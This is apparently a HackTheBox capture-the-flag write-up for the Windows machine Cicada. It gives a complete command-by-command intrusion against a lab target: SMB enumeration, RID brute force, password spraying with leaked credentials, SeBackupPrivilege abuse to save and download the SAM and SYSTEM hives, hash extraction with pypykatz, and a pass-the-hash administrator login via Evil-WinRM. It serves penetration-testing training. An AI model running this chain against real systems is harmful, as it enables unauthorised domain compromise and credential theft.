---
title: "Cicada HackTheBox Writeup: SMB Enumeration and SeBackupPrivilege"
description: >-
  Cicada HackTheBox Easy Windows machine writeup covering SMB Enumeration
  (RID-Brute), Information Leakage (User Description) (netexec), Privilege
  Escalation (SeBackupPrivilege), SAM Extraction (pypykat
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - windows
  - easy
  - cicada
  - smb-enumeration-rid-brute
  - information-leakage-user-description-netexec
  - privilege-escalation-sebackupprivilege
  - sam-extraction-pypykatz
  - pass-the-hash-evilwinrm
  - penetration-testing
  - privilege-escalation
---

# Cicada

{% embed url="https://app.hackthebox.com/machines/Cicada" %}

{% hint style="warning" %}
**Skills:**

* SMB Enumeration (RID-Brute)
* Information Leakage (User Description) (netexec)
* Privilege Escalation (SeBackupPrivilege)
* SAM Extraction (pypykatz)
* Pass-the-Hash (EvilWinRM)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/{B59317FF-FB85-4ABD-A72D-4C2AB2E295D2}.png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (797).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.11.35 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (798).png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Using the extractPorts function to in a concise format display open ports and copy them into the clipboard (53.88,135,139.389,445,464,593,636,3268,3269,5985,5169)

<figure><img src="../../../.gitbook/assets/image (799).png" alt=""><figcaption></figcaption></figure>

Port Version Scan with Nmap:

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p53,88,135,139,389,445,464,593,636,3268,3269,5985,55169 10.10.11.35 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (800).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{74D491D3-7D9E-4B51-9747-DB1D4934D598}.png" alt=""><figcaption></figcaption></figure>

To resolve domain names to IP addresses via DNS, the domain name associated with its IP address is inserted into the `/etc/hosts` file:

<figure><img src="../../../.gitbook/assets/image (801).png" alt=""><figcaption></figcaption></figure>

### Port 445 - SMB

**SMB listing with smbmap**

To list shared resources with a null session:

```bash
smbmap -H 10.10.11.35 -u 'null'
```

<figure><img src="../../../.gitbook/assets/{32BBA777-A779-4827-BB71-A6B36E0CA98D}.png" alt=""><figcaption></figcaption></figure>

The **HR** folder contains an interesting text file. We explore its content:

```bash
smbmap -H 10.10.11.35 -u 'null' -r HR
```

<figure><img src="../../../.gitbook/assets/image (802).png" alt=""><figcaption></figcaption></figure>

**Download file**

We access sharing and download the file:

```bash
smbclient //10.10.11.35/HR -N
get "Notice from HR.txt"
```

<figure><img src="../../../.gitbook/assets/image (803).png" alt=""><figcaption></figcaption></figure>

The file contains a password

* password: `Cicada$M6Corpb*@Lp#nZp!8`

<figure><img src="../../../.gitbook/assets/image (804).png" alt=""><figcaption></figcaption></figure>

## RID-Brute list

#### To identify users of the domain, we launch a RID-Brute attack:

```bash
crackmapexec smb 10.10.11.35 -u 'Guest' -p "" --rid-brute
```

> The `--rid-brute` parameter is used to perform a /_/_ brute force attack/_/_ on **RID (Related Identifiers)** users in a Windows domain. A RID is part of a user's unique identifier in a Windows system and is generally used to identify user accounts and groups

<figure><img src="../../../.gitbook/assets/{2A5D72BB-3931-490A-A31B-C3A9D1B42C52}.png" alt=""><figcaption></figcaption></figure>

Here is the list of users found:

```
Administrator
Guest
krbtgt
CICADA-DC$
john.smoulder
sarah.dantelia
michael.wrightson
david.orelious
emily.oscars
```

#### User validation

We test the password found for all users:

```bash
crackmapexec smb 10.10.11.35 -u users.txt -p 'Cicada$M6Corpb*@Lp#nZp!8'
```

The user **michael.wrightson** uses this password.

<figure><img src="../../../.gitbook/assets/image (807).png" alt=""><figcaption></figcaption></figure>

### User Michael:

### Enumeration with netexec

We use **michael.wrightson** credentials to explore further:

```bash
netexec smb 10.10.11.35 -u 'michael.wrightson' -p 'Cicada$M6Corpb*@Lp#nZp!8' --users
```

<figure><img src="../../../.gitbook/assets/{B3D3F99E-A22B-4BC1-8C00-C79341B106DC}.png" alt=""><figcaption></figcaption></figure>

This reveals the user's clear password **david.orelious**:

* username: `david.orelious`
* password: `aRt$Lp#7t*VQ!3`

/_/Validation and SMB enumeration with the credentials in //_ **david.orelious**

### Pivoting User David

We validate david.orelious IDs with CrackMapExec:

```bash
crackmapexec smb 10.10.11.35 -u 'david.orelious' -p 'aRt$Lp#7t*VQ!3'
```

<figure><img src="../../../.gitbook/assets/image (808).png" alt=""><figcaption></figcaption></figure>

Then we explore the SMB shares accessible on the target with smbmap:

```bash
smbmap -H 10.10.11.35 -u david.orelious
```

<figure><img src="../../../.gitbook/assets/image (809).png" alt=""><figcaption></figcaption></figure>

We then connect to DEV sharing with smbclient:

```bash
smbclient //10.10.11.35/DEV -U david.orelious
```

In this sharing we find a script named backup/ script.ps1.

<figure><img src="../../../.gitbook/assets/{DD71513F-0CE1-4AC7-BC20-E1974106A32A}.png" alt=""><figcaption></figcaption></figure>

### Pivoting User Emily

We download the backup/ script.ps1 script with the get command and discover user IDs emily.oscars

* username: emily.oscars
* password: Q!3@Lp#M6b/\*7t/\*Vt

<figure><img src="../../../.gitbook/assets/image (810).png" alt=""><figcaption></figcaption></figure>

We validate these credentials with CrackMapExec:

```bash
crackmapexec smb 10.10.11.35 -u 'emily.oscars' -p 'Q!3@Lp#M6b*7t*Vt'
```

Then we connect to the machine with Evil-WinRM:

```bash
evil-winrm -i 10.10.11.35 -u 'emily.oscars' -p 'Q!3@Lp#M6b*7t*Vt'
```

<figure><img src="../../../.gitbook/assets/image (811).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt

We retrieve the flag from the user.txt file.

<figure><img src="../../../.gitbook/assets/image (812).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation

### whoami /priv - SeBackupPrivilege

{% embed url="https://starlox.medium.com/windows-privesc-with-sebackupprivilege-enable-b9e949219caf" %}

**Privilege Check**

For starters, let's check the privileges of the current user. Run the following command to check if the user has the `SeBackupPrivilege` privilege:

```bash
whoami /priv
```

<figure><img src="../../../.gitbook/assets/image (2712).png" alt=""><figcaption></figcaption></figure>

**Download necessary DLL files**

To abuse these privileges, download the DLL files to the victim machine. They are available [here](https://github.com/giuliano108/SeBackupPrivilege).

1. **SeBackupPrivilegeCmdLets.dll**

{% embed url="https://github.com/giuliano108/SeBackupPrivilege/blob/master/SeBackupPrivilegeCmdLets/bin/Debug/SeBackupPrivilegeCmdLets.dll" %}

2. **SeBackupPrivilegeUtils.dll**

{% embed url="https://github.com/giuliano108/SeBackupPrivilege/blob/master/SeBackupPrivilegeCmdLets/bin/Debug/SeBackupPrivilegeUtils.dll" %}

Download these files to the victim's machine using the following commands

```powershell
upload SeBackupPrivilegeCmdLets.dll
upload SeBackupPrivilegeUtils.dll
```

<figure><img src="../../../.gitbook/assets/image (2713).png" alt=""><figcaption></figcaption></figure>

**Loading DLL Modules**

Once the DLL files are downloaded, load them into the PowerShell session using the following commands:

```powershell
Import-Module ./SeBackupPrivilegeCmdLets.dll
Import-Module ./SeBackupPrivilegeUtils.dll
```

**Back up the SAM and SYSTEM files**

We will now save the `SAM` and `SYSTEM` files that contain the user identification information. Use the following commands to save them:

```powershell
reg save hklm/sam sam
reg save hklm/system system
```

<figure><img src="../../../.gitbook/assets/image (2715).png" alt=""><figcaption></figcaption></figure>

**Download SAM and SYSTEM files**

After saving the files, you can download them to your virtual machine (VM) to scan them:

```powershell
download sam
download system
```

<figure><img src="../../../.gitbook/assets/image (2716).png" alt=""><figcaption></figcaption></figure>

### **Extracting hashes from the SAM file**

Use `samdump2` to extract hashes from `SAM` and `SYSTEM` files:

```bash
samdump2 system sam
```

<figure><img src="../../../.gitbook/assets/image (2718).png" alt=""><figcaption></figcaption></figure>

If this command does not work, you can try `pypykatz` to extract the hashes directly:

```bash
pypykatz registry system --sam sam
```

<figure><img src="../../../.gitbook/assets/image (2717).png" alt=""><figcaption></figcaption></figure>

This should provide a valid hash, for example:

* hash: `2b87e7c93a3e8a0ea4a581937016f341`

### **Pass-the-Hash with Evil-WinRM**

Now that you have the hash, you can use it to perform a "Pass-the-Hash" and connect to the target machine using `evil-winrm`:

```bash
evil-winrm  -i 10.10.11.35 -u administrator -H 2b87e7c93a3e8a0ea4a581937016f341
```

<figure><img src="../../../.gitbook/assets/{97029CC7-1C0D-4857-984D-5B10A40D1DD8}.png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/{51FD37ED-70B8-4CB1-BF29-FF915302BBBE}.png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{4F7CCF65-DFFC-4675-AD9B-9373499A0D92}.png" alt=""><figcaption></figcaption></figure>
